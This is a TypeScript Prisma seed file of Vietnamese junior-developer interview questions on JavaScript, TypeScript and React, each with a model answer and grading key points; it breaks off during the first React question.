import { PrismaClient, QuestionType, DifficultyLevel } from '@prisma/client'
import { PrismaPg } from '@prisma/adapter-pg'

// Tạo Prisma client với adapter (Prisma 7)
const adapter = new PrismaPg({
  connectionString: process.env.DATABASE_URL!,
})
const prisma = new PrismaClient({ adapter })

// ============================================
// SEED DATA: FULL-STACK WEB DEVELOPMENT (56 câu, trọng tâm Junior/Fresher)
// JavaScript · TypeScript · React · Next.js · Node.js · Database/Prisma · Web Security
// ============================================

const questions = [
  // ---------- JAVASCRIPT (10 câu) ----------
  {
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'closure', 'core'],
        questionText: 'Closure trong JavaScript là gì? Cho một ví dụ thực tế.',
          answerText: `**Định nghĩa:**

Closure là hiện tượng một hàm "ghi nhớ" và có thể truy cập được các biến thuộc scope (phạm vi) bên ngoài nó, ngay cả khi hàm bên ngoài đó đã chạy xong.

**Vì sao xảy ra:**
- Mỗi khi một hàm được tạo, nó mang theo một tham chiếu tới môi trường (lexical scope) nơi nó được định nghĩa.
- Biến bên ngoài không bị garbage collector dọn dẹp vì hàm bên trong vẫn còn "giữ" tham chiếu tới nó.

**Ví dụ thực tế:**
\`\`\`javascript
function createCounter() {
  let count = 0;
  return function () {
    count += 1;
    return count;
  };
}

const counter = createCounter();
counter(); // 1
counter(); // 2
\`\`\`
Biến \`count\` không hề bị mất đi giữa các lần gọi \`counter()\` — đây chính là closure.

**Ứng dụng thực tế:** tạo biến private (encapsulation), currying, debounce/throttle, module pattern, giữ state trong custom hook của React (useState/useRef thực chất cũng dựa trên nguyên lý closure).`,
            keyPoints: [
              'Nêu đúng định nghĩa: hàm ghi nhớ scope bên ngoài',
              'Giải thích được lý do (lexical scope, tham chiếu)',
              'Đưa ra ví dụ code minh họa cụ thể',
              'Nêu được ít nhất một ứng dụng thực tế (private variable, debounce...)',
            ],
              cueKeywords: ['lexical scope', 'ghi nhớ biến', 'private variable'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'hoisting', 'core'],
        questionText: 'Hoisting trong JavaScript hoạt động như thế nào?',
          answerText: `**Định nghĩa:**

Hoisting là cơ chế JavaScript "đưa" phần khai báo (declaration) của biến và hàm lên đầu scope trước khi code thực sự chạy — nhưng phần gán giá trị (assignment) thì KHÔNG được đưa lên.

**Chi tiết theo từng loại:**
- \`var\`: được hoisting và tự động khởi tạo giá trị \`undefined\`. Vì vậy truy cập trước khi khai báo không lỗi, chỉ trả về \`undefined\`.
- \`let\` / \`const\`: cũng được hoisting nhưng nằm trong "Temporal Dead Zone" (TDZ) — truy cập trước khi khai báo sẽ ném lỗi \`ReferenceError\`.
- \`function\` declaration (\`function foo() {}\`): được hoisting toàn bộ (cả phần thân hàm), nên có thể gọi hàm trước khi nó xuất hiện trong code.
- \`function\` expression / arrow function gán vào biến: chỉ hoisting phần khai báo biến, không hoisting phần gán, nên gọi trước sẽ lỗi.

**Ví dụ:**
\`\`\`javascript
console.log(a); // undefined (var được hoisting)
var a = 5;

console.log(b); // ReferenceError (TDZ)
let b = 10;
\`\`\`

**Lưu ý khi trả lời phỏng vấn:** nên nhấn mạnh sự khác biệt giữa \`var\` và \`let/const\` vì đây là điểm hay bị hỏi xoáy sâu thêm.`,
            keyPoints: [
              'Giải thích đúng khái niệm hoisting (đưa khai báo lên trên)',
              'Phân biệt được var/let/const trong hoisting',
              'Nhắc đến Temporal Dead Zone (TDZ)',
              'Có ví dụ minh họa rõ ràng',
            ],
              cueKeywords: ['khai báo', 'Temporal Dead Zone', 'var vs let'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'var', 'let', 'const'],
        questionText: 'Sự khác nhau giữa var, let và const trong JavaScript là gì?',
          answerText: `**Bảng so sánh nhanh:**

| Đặc điểm | var | let | const |
|---|---|---|---|
| Phạm vi (scope) | function scope | block scope | block scope |
| Hoisting | có, khởi tạo \`undefined\` | có, nhưng nằm trong TDZ | có, nhưng nằm trong TDZ |
| Khai báo lại | được | không được | không được |
| Gán lại giá trị | được | được | không được |
| Gắn vào \`window\` (global) | có (ở top-level) | không | không |

**Giải thích thêm:**
- \`var\` chỉ tôn trọng phạm vi hàm (function scope), nên dễ gây bug khi dùng trong vòng lặp hoặc block \`if\`.
- \`let\` và \`const\` tôn trọng phạm vi khối (block scope — trong \`{}\`), an toàn hơn, là lựa chọn mặc định trong code hiện đại.
- \`const\` không cho gán lại **biến**, nhưng nếu biến đó là object/array thì vẫn có thể thay đổi **thuộc tính bên trong** (vì const chỉ khoá tham chiếu, không khoá nội dung).

**Best practice:** ưu tiên \`const\`, chỉ dùng \`let\` khi biến chắc chắn sẽ bị gán lại, hạn chế tối đa dùng \`var\` trong code mới.`,
            keyPoints: [
              'Phân biệt đúng function scope vs block scope',
              'Nêu được sự khác nhau về khai báo lại / gán lại',
              'Giải thích const chỉ khoá tham chiếu chứ không khoá nội dung object',
              'Đưa ra best practice khi dùng loại nào',
            ],
              cueKeywords: ['block scope', 'function scope', 'reassign'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'event_loop', 'async'],
        questionText: 'Event Loop trong JavaScript hoạt động như thế nào? Giải thích call stack, task queue và microtask queue.',
          answerText: `**Bối cảnh:** JavaScript là ngôn ngữ single-threaded (chỉ có 1 luồng thực thi), nhưng vẫn xử lý được các tác vụ bất đồng bộ (setTimeout, fetch, Promise...) nhờ Event Loop.

**Các thành phần chính:**

1. **Call Stack:** nơi các function đang được thực thi được xếp chồng lên nhau (LIFO). Code đồng bộ chạy trực tiếp ở đây.
2. **Web APIs / Node APIs:** các tác vụ bất đồng bộ (timer, network request, DOM event) được trình duyệt/Node xử lý riêng bên ngoài call stack.
3. **Microtask Queue:** chứa callback của \`Promise.then/catch/finally\`, \`async/await\`, \`queueMicrotask\`.
4. **Macrotask Queue (Task Queue):** chứa callback của \`setTimeout\`, \`setInterval\`, sự kiện I/O, sự kiện UI.

**Quy trình hoạt động:**
- Call stack chạy hết code đồng bộ trước.
- Sau khi call stack rỗng, Event Loop kiểm tra Microtask Queue trước — chạy **toàn bộ** microtask hiện có (kể cả microtask mới sinh ra trong lúc chạy).
- Sau khi microtask queue rỗng, Event Loop mới lấy **một** task tiếp theo từ Macrotask Queue để chạy, rồi lặp lại chu trình.

**Ví dụ kinh điển:**
\`\`\`javascript
console.log('1');
setTimeout(() => console.log('2'), 0);
Promise.resolve().then(() => console.log('3'));
console.log('4');
// Kết quả: 1, 4, 3, 2
\`\`\`
Microtask (\`Promise.then\`) luôn được ưu tiên chạy trước Macrotask (\`setTimeout\`) dù cả hai đều đặt delay bằng 0.`,
            keyPoints: [
              'Giải thích JavaScript single-threaded nhưng xử lý async được nhờ Event Loop',
              'Phân biệt đúng Call Stack, Microtask Queue, Macrotask Queue',
              'Nêu đúng thứ tự ưu tiên: microtask chạy hết trước khi lấy task tiếp theo',
              'Có ví dụ minh họa thứ tự output cụ thể',
            ],
              cueKeywords: ['call stack', 'microtask', 'macrotask'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'promise', 'async'],
        questionText: 'Promise là gì? Vì sao Promise ra đời để thay thế callback?',
          answerText: `**Định nghĩa:**

Promise là một object đại diện cho kết quả của một tác vụ bất đồng bộ, có thể ở 1 trong 3 trạng thái: \`pending\` (đang chờ), \`fulfilled\` (thành công), \`rejected\` (thất bại).

**Vấn đề của callback trước đây:**
- **Callback Hell:** khi nhiều tác vụ bất đồng bộ phụ thuộc nhau, code bị lồng nhiều tầng (\`callback trong callback trong callback\`), rất khó đọc và bảo trì.
- **Khó xử lý lỗi tập trung:** mỗi callback phải tự xử lý lỗi riêng, dễ sót.
- **Khó kết hợp nhiều tác vụ song song** (chạy nhiều request cùng lúc rồi chờ tất cả xong).

**Promise giải quyết bằng cách:**
- Cho phép nối chuỗi bằng \`.then()\` thay vì lồng nhau — code phẳng, dễ đọc hơn.
- Có \`.catch()\` xử lý lỗi tập trung ở một chỗ.
- Có các hàm hỗ trợ như \`Promise.all()\`, \`Promise.race()\`, \`Promise.allSettled()\` để xử lý nhiều tác vụ song song.

**Ví dụ:**
\`\`\`javascript
fetchUser(id)
  .then(user => fetchOrders(user.id))
  .then(orders => console.log(orders))
  .catch(err => console.error(err));
\`\`\`

**Lưu ý:** \`async/await\` (câu hỏi tiếp theo) thực chất là cú pháp "đường" (syntactic sugar) giúp viết Promise trông giống code đồng bộ, dễ đọc hơn nữa.`,
            keyPoints: [
              'Nêu đúng 3 trạng thái của Promise',
              'Giải thích được vấn đề callback hell mà Promise giải quyết',
              'Nhắc đến khả năng xử lý lỗi tập trung bằng .catch()',
              'Biết ít nhất một hàm hỗ trợ như Promise.all',
            ],
              cueKeywords: ['callback hell', 'pending/fulfilled/rejected', 'Promise.all'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'async_await', 'promise'],
        questionText: 'async/await hoạt động như thế nào? Khác gì so với dùng .then()?',
          answerText: `**Định nghĩa:**

\`async/await\` là cú pháp giúp viết code bất đồng bộ (dựa trên Promise) theo phong cách trông giống code đồng bộ, dễ đọc và dễ debug hơn.

**Cách hoạt động:**
- Từ khóa \`async\` đặt trước một hàm sẽ khiến hàm đó luôn trả về một Promise.
- Từ khóa \`await\` chỉ dùng được bên trong hàm \`async\`, có tác dụng "tạm dừng" việc thực thi hàm đó cho tới khi Promise được resolve/reject — nhưng KHÔNG chặn (block) toàn bộ luồng chính (main thread) của JavaScript.

**So sánh với .then():**
\`\`\`javascript
// Dùng .then()
function getUser(id) {
  return fetchUser(id)
    .then(user => fetchOrders(user.id))
    .then(orders => orders.length);
}

// Dùng async/await — dễ đọc hơn, đặc biệt khi có nhiều bước
async function getUser(id) {
  const user = await fetchUser(id);
  const orders = await fetchOrders(user.id);
  return orders.length;
}
\`\`\`

**Xử lý lỗi:** với async/await dùng \`try/catch\` thay vì \`.catch()\`, giúp gộp xử lý lỗi cho nhiều bước bất đồng bộ liên tiếp vào một khối duy nhất.

**Lưu ý dễ mắc lỗi:** nếu có nhiều tác vụ độc lập (không phụ thuộc nhau), dùng \`await\` tuần tự sẽ chậm hơn không cần thiết — nên dùng \`Promise.all([task1, task2])\` để chạy song song.`,
            keyPoints: [
              'Giải thích async luôn trả về Promise',
              'Giải thích await tạm dừng hàm chứ không block main thread',
              'So sánh code async/await với .then() để thấy dễ đọc hơn',
              'Nhắc đến try/catch để xử lý lỗi',
              'Biết lưu ý về việc dùng Promise.all khi các tác vụ độc lập',
            ],
              cueKeywords: ['try/catch', 'không block main thread', 'Promise.all'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'this', 'core'],
        questionText: 'Từ khóa this trong JavaScript được xác định như thế nào?',
          answerText: `**Nguyên tắc cốt lõi:** giá trị của \`this\` không được quyết định lúc khai báo hàm, mà được quyết định **lúc hàm được gọi** (dựa vào cách gọi, không phải nơi khai báo) — ngoại trừ arrow function.

**Các trường hợp phổ biến:**

1. **Gọi như một phương thức của object:** \`obj.method()\` → \`this\` là \`obj\`.
2. **Gọi như một hàm thường:** \`foo()\` → \`this\` là \`undefined\` (strict mode) hoặc \`window\`/\`global\` (non-strict).
3. **Constructor với \`new\`:** \`new Foo()\` → \`this\` là instance mới được tạo.
4. **\`call\` / \`apply\` / \`bind\`:** cho phép chỉ định \`this\` thủ công.
5. **Arrow function:** KHÔNG có \`this\` riêng — nó lấy \`this\` từ scope bên ngoài (lexical \`this\`) tại thời điểm khai báo.

**Ví dụ minh họa lỗi thường gặp:**
\`\`\`javascript
const obj = {
  name: 'Web',
  greet: function () {
    setTimeout(function () {
      console.log(this.name); // undefined — this ở đây là window/undefined
    }, 100);
  },
};
\`\`\`
Cách sửa: dùng arrow function cho callback bên trong \`setTimeout\` để nó kế thừa \`this\` của \`greet\`, hoặc dùng \`.bind(this)\`.

**Vì sao hay bị hỏi:** đây là lỗi rất phổ biến với người mới, đặc biệt khi dùng callback lồng trong method của object hoặc class component.`,
            keyPoints: [
              'Nêu đúng nguyên tắc: this được xác định lúc gọi hàm chứ không phải lúc khai báo',
              'Liệt kê được ít nhất 3 trường hợp gọi hàm khác nhau',
              'Giải thích arrow function có lexical this',
              'Đưa ra ví dụ về lỗi mất this trong callback và cách sửa',
            ],
              cueKeywords: ['lexical this', 'call/apply/bind', 'arrow function'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'arrow_function', 'core'],
        questionText: 'Arrow function khác function thông thường ở những điểm nào?',
          answerText: `**Các điểm khác biệt chính:**

1. **this:** arrow function không có \`this\` riêng, luôn lấy \`this\` từ scope bên ngoài (lexical this). Function thường có \`this\` riêng, phụ thuộc vào cách gọi.
2. **Không dùng được với \`new\`:** arrow function không thể làm constructor, gọi \`new ArrowFn()\` sẽ báo lỗi.
3. **Không có \`arguments\` object:** arrow function không có biến \`arguments\` riêng (nếu cần, phải dùng rest parameter \`...args\`).
4. **Không có \`prototype\`:** arrow function không có thuộc tính \`prototype\`.
5. **Cú pháp ngắn gọn hơn:** đặc biệt hữu ích khi viết callback ngắn hoặc hàm thuần (pure function) trong các phương thức mảng như \`map\`, \`filter\`.

**Khi nào nên dùng arrow function:**
- Callback ngắn gọn: \`array.map(x => x * 2)\`
- Khi cần giữ nguyên \`this\` của scope cha (rất hay gặp trong React: event handler, hàm trong \`useEffect\`).

**Khi nào KHÔNG nên dùng:**
- Định nghĩa method trong object literal cần dùng \`this\` trỏ tới chính object đó.
- Định nghĩa constructor/class method truyền thống.
- Khi cần dùng \`arguments\` object.`,
            keyPoints: [
              'Nêu đúng khác biệt về this (lexical vs dynamic)',
              'Nhắc đến việc arrow function không dùng được với new',
              'Nhắc đến việc không có arguments object riêng',
              'Đưa ra tình huống nên/không nên dùng arrow function',
            ],
              cueKeywords: ['lexical this', 'không có prototype', 'arguments'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'equality', 'core'],
        questionText: 'Sự khác nhau giữa == và === trong JavaScript là gì?',
          answerText: `**Định nghĩa:**
- \`===\` (strict equality): so sánh cả **giá trị** và **kiểu dữ liệu**, không tự động chuyển đổi kiểu (type coercion).
- \`==\` (loose equality): tự động chuyển đổi kiểu dữ liệu của hai bên về cùng một kiểu trước khi so sánh, có thể gây ra kết quả gây bất ngờ.

**Ví dụ minh họa:**
\`\`\`javascript
1 == '1'    // true  (chuyển '1' thành số 1 rồi so sánh)
1 === '1'   // false (khác kiểu: number vs string)

0 == false  // true
0 === false // false

null == undefined  // true
null === undefined // false

'' == 0     // true  (dễ gây bug)
NaN == NaN  // false (NaN không bằng chính nó, kể cả với ===)
\`\`\`

**Best practice:** hầu hết các dự án hiện đại (và ESLint mặc định) đều khuyến nghị **luôn dùng \`===\`** để tránh các trường hợp chuyển đổi kiểu ngầm gây bug khó phát hiện. Chỉ dùng \`==\` trong trường hợp cố ý muốn kiểm tra \`null\`/\`undefined\` cùng lúc: \`if (value == null)\`.`,
            keyPoints: [
              'Giải thích đúng === so sánh cả kiểu, == tự động ép kiểu',
              'Đưa ra ví dụ cụ thể có kết quả gây bất ngờ',
              'Nhắc đến trường hợp đặc biệt NaN == NaN là false',
              'Nêu best practice nên dùng === trong đa số trường hợp',
            ],
              cueKeywords: ['type coercion', 'strict equality', 'best practice'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'javascript',
      tags: ['javascript', 'prototype', 'oop'],
        questionText: 'Prototype và prototype chain trong JavaScript là gì?',
          answerText: `**Định nghĩa:**

JavaScript là ngôn ngữ hướng đối tượng dựa trên prototype (prototype-based), khác với các ngôn ngữ class-based truyền thống. Mỗi object trong JavaScript có một thuộc tính ẩn (\`[[Prototype]]\`, truy cập qua \`__proto__\` hoặc \`Object.getPrototypeOf()\`) trỏ tới một object khác — object đó gọi là **prototype** của nó.

**Prototype chain hoạt động ra sao:**
- Khi truy cập một thuộc tính/phương thức trên object mà object đó không có, JavaScript sẽ tự động tìm lên \`prototype\` của nó, rồi tiếp tục tìm lên \`prototype\` của prototype đó... cho tới khi tìm thấy hoặc chạm \`null\` (đỉnh của chuỗi).
- Đây chính là cơ chế giúp các object có thể "kế thừa" thuộc tính/phương thức lẫn nhau mà không cần copy dữ liệu.

**Ví dụ:**
\`\`\`javascript
const animal = { eats: true };
const rabbit = Object.create(animal);
rabbit.jumps = true;

console.log(rabbit.eats);  // true — tìm thấy trên prototype (animal)
console.log(rabbit.jumps); // true — thuộc tính của chính rabbit
\`\`\`

**Liên hệ với \`class\`:** cú pháp \`class\` trong ES6 thực chất chỉ là "đường cú pháp" (syntactic sugar) bên trên cơ chế prototype — khi bạn dùng \`extends\`, JavaScript vẫn đang thiết lập prototype chain ở phía dưới.`,
            keyPoints: [
              'Giải thích đúng mỗi object có [[Prototype]] trỏ tới object khác',
              'Giải thích cơ chế tìm kiếm thuộc tính đi ngược lên chuỗi prototype',
              'Có ví dụ minh họa Object.create hoặc kế thừa cụ thể',
              'Liên hệ được với cú pháp class (syntactic sugar)',
            ],
              cueKeywords: ['prototype chain', 'Object.create', 'kế thừa'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },

// ---------- TYPESCRIPT (6 câu) ----------
{
  type: 'technical',
    topic: 'typescript',
      tags: ['typescript', 'basics'],
        questionText: 'TypeScript là gì? Lợi ích so với JavaScript thuần là gì?',
          answerText: `**Định nghĩa:**

TypeScript là một ngôn ngữ lập trình do Microsoft phát triển, được xây dựng như một "superset" (tập mở rộng) của JavaScript — nghĩa là mọi code JavaScript hợp lệ đều là code TypeScript hợp lệ. TypeScript bổ sung hệ thống kiểu dữ liệu tĩnh (static typing) và được biên dịch (compile) về JavaScript thuần để chạy trên trình duyệt/Node.js.

**Lợi ích chính:**
- **Phát hiện lỗi sớm:** nhiều lỗi liên quan đến kiểu dữ liệu (gọi sai tên thuộc tính, truyền sai kiểu tham số) được phát hiện ngay lúc code thay vì phải chạy mới biết.
- **Tự động gợi ý (IntelliSense) mạnh hơn:** editor hiểu rõ kiểu dữ liệu nên gợi ý chính xác thuộc tính, phương thức.
- **Code dễ đọc, dễ bảo trì hơn:** kiểu dữ liệu đóng vai trò như tài liệu sống, người đọc code hiểu ngay input/output của hàm là gì.
- **Refactor an toàn hơn:** khi đổi tên/thay đổi cấu trúc dữ liệu, TypeScript báo lỗi ngay tại mọi nơi bị ảnh hưởng.

**Đánh đổi:** cần thời gian học thêm cú pháp, đôi khi tốn thời gian định nghĩa type cho dữ liệu phức tạp — nhưng lợi ích về lâu dài (đặc biệt với dự án lớn, nhiều người cùng code) thường lớn hơn chi phí bỏ ra.`,
            keyPoints: [
              'Nêu đúng TypeScript là superset của JavaScript, cần compile',
              'Nhắc đến static typing giúp phát hiện lỗi sớm',
              'Nêu được lợi ích về IntelliSense/tự động gợi ý',
              'Nhắc đến lợi ích refactor an toàn hơn',
            ],
              cueKeywords: ['superset', 'static typing', 'compile-time'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'typescript',
      tags: ['typescript', 'interface', 'type'],
        questionText: 'interface và type trong TypeScript khác nhau như thế nào?',
          answerText: `**Điểm giống nhau:** cả hai đều dùng để định nghĩa "hình dạng" (shape) của một object — mô tả object đó có những thuộc tính gì, kiểu dữ liệu ra sao. Trong đa số trường hợp cơ bản, hai cách viết có thể thay thế cho nhau.

**Điểm khác biệt chính:**

| Đặc điểm | interface | type |
|---|---|---|
| Khai báo lại (declaration merging) | Được — khai báo cùng tên nhiều lần sẽ tự động gộp lại | Không được — sẽ báo lỗi trùng tên |
| Mở rộng (extend) | Dùng \`extends\` | Dùng \`&\` (intersection) |
| Định nghĩa union type | Không làm được trực tiếp | Làm được: \`type Status = 'active' | 'inactive'\` |
| Định nghĩa cho primitive/tuple | Không phù hợp | Phù hợp: \`type ID = string | number\` |

**Khi nào nên dùng loại nào:**
- Dùng \`interface\` khi định nghĩa shape cho object/class, đặc biệt khi cần khả năng mở rộng (declaration merging) — ví dụ định nghĩa props của component React.
- Dùng \`type\` khi cần union type, intersection type phức tạp, hoặc định nghĩa alias cho kiểu dữ liệu không phải object (string, number, tuple, function type).

**Thực tế:** nhiều team chọn một quy ước thống nhất (ví dụ luôn dùng \`type\` cho props) để nhất quán trong toàn bộ codebase.`,
            keyPoints: [
              'Nêu đúng điểm giống nhau: đều mô tả shape của dữ liệu',
              'Nhắc đến declaration merging chỉ có ở interface',
              'Nhắc đến type hỗ trợ union/intersection còn interface thì hạn chế',
              'Đưa ra gợi ý khi nào nên dùng loại nào',
            ],
              cueKeywords: ['declaration merging', 'union type', 'extends vs &'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'typescript',
      tags: ['typescript', 'generics'],
        questionText: 'Generic trong TypeScript dùng để làm gì? Cho ví dụ.',
          answerText: `**Vấn đề cần giải quyết:**

Nếu không có generic, để viết một hàm dùng được cho nhiều kiểu dữ liệu khác nhau, ta phải hoặc dùng \`any\` (mất hết type-safety) hoặc viết lặp lại nhiều phiên bản hàm cho từng kiểu dữ liệu.

**Generic là gì:**

Generic cho phép định nghĩa một "kiểu dữ liệu tham số hoá" (type parameter, thường ký hiệu \`T\`) — kiểu dữ liệu thực tế sẽ được xác định tại thời điểm hàm/class đó được sử dụng, nhưng vẫn giữ được đầy đủ type-safety.

**Ví dụ minh họa:**
\`\`\`typescript
// Không có generic — mất type-safety
function firstElementBad(arr: any[]): any {
  return arr[0];
}

// Có generic — vẫn giữ đúng kiểu dữ liệu đầu vào/ra
function firstElement<T>(arr: T[]): T {
  return arr[0];
}

const num = firstElement([1, 2, 3]);       // TypeScript hiểu num: number
const str = firstElement(['a', 'b', 'c']); // TypeScript hiểu str: string
\`\`\`

**Ứng dụng thực tế:** rất phổ biến khi viết custom hook trong React (\`useState<T>\`), viết hàm gọi API dùng chung cho nhiều loại response (\`fetchData<T>(url): Promise<T>\`), hoặc định nghĩa component tái sử dụng (List component nhận generic type cho từng loại item).`,
            keyPoints: [
              'Nêu đúng vấn đề generic giải quyết (tránh dùng any, tránh lặp code)',
              'Giải thích type parameter được xác định lúc sử dụng',
              'Có ví dụ code minh họa cụ thể, so sánh có/không có generic',
              'Nêu được ứng dụng thực tế (custom hook, hàm gọi API...)',
            ],
              cueKeywords: ['type parameter', 'tái sử dụng', 'type-safety'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'typescript',
      tags: ['typescript', 'any', 'unknown', 'never'],
        questionText: 'any, unknown và never trong TypeScript khác nhau như thế nào?',
          answerText: `**any:**
- Tắt hoàn toàn kiểm tra kiểu dữ liệu — biến kiểu \`any\` có thể được gán bất kỳ giá trị nào và gọi bất kỳ thuộc tính/phương thức nào mà không bị TypeScript báo lỗi.
- Nên hạn chế tối đa dùng \`any\` vì nó làm mất đi toàn bộ lợi ích của TypeScript (giống như "tắt" TypeScript cho biến đó).

**unknown:**
- Cũng có thể nhận bất kỳ giá trị nào (giống \`any\`), nhưng **an toàn hơn**: TypeScript bắt buộc phải kiểm tra kiểu dữ liệu (type narrowing) trước khi cho phép sử dụng giá trị đó.
\`\`\`typescript
function process(value: unknown) {
  // value.toUpperCase(); // Lỗi! chưa xác định kiểu
  if (typeof value === 'string') {
    value.toUpperCase(); // OK, đã narrow về string
  }
}
\`\`\`
- Là lựa chọn an toàn hơn \`any\` khi thực sự không biết trước kiểu dữ liệu (ví dụ dữ liệu trả về từ API bên ngoài, kết quả \`JSON.parse\`).

**never:**
- Đại diện cho kiểu dữ liệu của giá trị **không bao giờ xảy ra** — thường dùng cho hàm luôn ném lỗi (throw) hoặc chạy vô hạn (không bao giờ return), hoặc trong exhaustiveness checking (đảm bảo đã xử lý hết mọi nhánh của một union type).

**Tóm tắt khi nào dùng:** ưu tiên \`unknown\` thay vì \`any\` khi cần một kiểu "chưa xác định trước"; dùng \`never\` để đánh dấu các nhánh code không thể/không nên xảy ra.`,
            keyPoints: [
              'Giải thích any tắt hoàn toàn type checking',
              'Giải thích unknown an toàn hơn any vì bắt buộc narrow trước khi dùng',
              'Có ví dụ minh họa type narrowing với unknown',
              'Giải thích never đại diện cho giá trị không bao giờ xảy ra',
            ],
              cueKeywords: ['type narrowing', 'type-safety', 'exhaustiveness'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'typescript',
      tags: ['typescript', 'optional_chaining', 'nullish_coalescing'],
        questionText: 'Optional chaining (?.) và nullish coalescing (??) dùng khi nào?',
          answerText: `**Optional chaining (\`?.\`):**

Cho phép truy cập thuộc tính lồng nhau trong object mà không cần viết nhiều điều kiện kiểm tra \`null\`/\`undefined\` thủ công. Nếu bất kỳ mắt xích nào trong chuỗi là \`null\` hoặc \`undefined\`, biểu thức sẽ dừng lại và trả về \`undefined\` ngay lập tức thay vì ném lỗi.

\`\`\`typescript
// Trước đây phải viết:
const city = user && user.address && user.address.city;

// Với optional chaining:
const city = user?.address?.city;
\`\`\`
Cũng dùng được để gọi hàm an toàn: \`user?.getFullName?.()\`.

**Nullish coalescing (\`??\`):**

Trả về giá trị bên phải **chỉ khi** giá trị bên trái là \`null\` hoặc \`undefined\` (khác với \`||\` — vốn coi cả \`0\`, \`''\`, \`false\` cũng là "falsy" nên dễ gây bug).

\`\`\`typescript
const count = 0;
console.log(count || 10); // 10 — SAI vì 0 bị coi là falsy
console.log(count ?? 10); // 0  — ĐÚNG vì 0 không phải null/undefined
\`\`\`

**Kết hợp hai toán tử:** thường dùng chung để lấy giá trị mặc định an toàn cho dữ liệu lồng nhau từ API:
\`\`\`typescript
const displayName = user?.profile?.nickname ?? 'Người dùng ẩn danh';
\`\`\``,
            keyPoints: [
              'Giải thích đúng optional chaining dừng chuỗi khi gặp null/undefined',
              'Giải thích đúng nullish coalescing chỉ xét null/undefined, không như ||',
              'Có ví dụ minh họa sự khác biệt giữa ?? và ||',
              'Đưa ra ví dụ kết hợp cả hai toán tử',
            ],
              cueKeywords: ['null/undefined', 'falsy vs nullish', 'giá trị mặc định'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'typescript',
      tags: ['typescript', 'utility_types'],
        questionText: 'Các Utility Types như Partial, Pick, Omit trong TypeScript dùng để làm gì?',
          answerText: `**Vấn đề chung:** khi đã có sẵn một type/interface, thay vì viết lại từ đầu một type mới tương tự, TypeScript cung cấp sẵn các "Utility Types" để biến đổi type có sẵn thành type mới.

**Partial<T>:** biến tất cả thuộc tính của \`T\` thành optional (có thể có hoặc không). Rất hữu ích khi viết hàm update (chỉ cần truyền một phần dữ liệu cần đổi).
\`\`\`typescript
interface User { id: string; name: string; email: string; }
function updateUser(id: string, data: Partial<User>) { /* ... */ }
updateUser('1', { name: 'New Name' }); // OK, không cần truyền hết
\`\`\`

**Pick<T, K>:** tạo type mới chỉ gồm một số thuộc tính được chọn từ \`T\`.
\`\`\`typescript
type UserPreview = Pick<User, 'id' | 'name'>; // chỉ còn id và name
\`\`\`

**Omit<T, K>:** ngược lại với Pick — tạo type mới bằng cách loại bỏ một số thuộc tính khỏi \`T\`.
\`\`\`typescript
type UserWithoutEmail = Omit<User, 'email'>;
\`\`\`

**Lợi ích chung:** tránh lặp lại định nghĩa type (DRY — Don't Repeat Yourself), khi type gốc thay đổi thì các type dẫn xuất từ nó cũng tự động cập nhật theo, giảm rủi ro type bị "lệch" nhau giữa các phần của code.`,
            keyPoints: [
              'Giải thích đúng chức năng của Partial',
              'Giải thích đúng chức năng của Pick',
              'Giải thích đúng chức năng của Omit',
              'Nêu được lợi ích chung: tránh lặp code, type luôn đồng bộ với type gốc',
            ],
              cueKeywords: ['Partial', 'Pick/Omit', 'DRY'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },

// ---------- REACT (10 câu) ----------
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'virtual_dom', 'basics'],
        questionText: 'React là gì? Virtual DOM hoạt động như thế nào?',
          answerText: `**React là gì:**

React là một thư viện JavaScript (do Meta phát triển) dùng để xây dựng giao diện người dùng (UI) theo hướng component — chia UI thành các khối nhỏ, độc lập, có thể tái sử dụng.

**Virtual DOM là gì:**

Virtual DOM là một object JavaScript nhẹ, đại diện (representation) cho cấu trúc DOM thật trong bộ nhớ. Thay vì thao tác trực tiếp lên DOM thật (vốn rất "nặng" và chậm mỗi khi thay đổi), React thao tác trên Virtual DOM trước.

**Quy trình hoạt động:**
1. Khi state/props thay đổi, React tạo ra một cây Virtual DOM mới.
2. React so sánh (diffing) cây Virtual DOM mới với cây Virtual DOM cũ để tìm ra phần nào thực sự thay đổi — quá trình này gọi là **Reconciliation**.
3. React chỉ cập nhật (patch) đúng những phần DOM thật đã thay đổi, thay vì render lại toàn bộ trang.

**Vì sao nhanh hơn:** thao tác trực tiếp lên DOM thật rất tốn kém (trình duyệt phải tính toán lại layout, repaint...). So sánh trên Virtual DOM (object JS thuần) rẻ hơn nhiều, giúp React chỉ cần chạm vào DOM thật ở mức tối thiểu cần thiết.

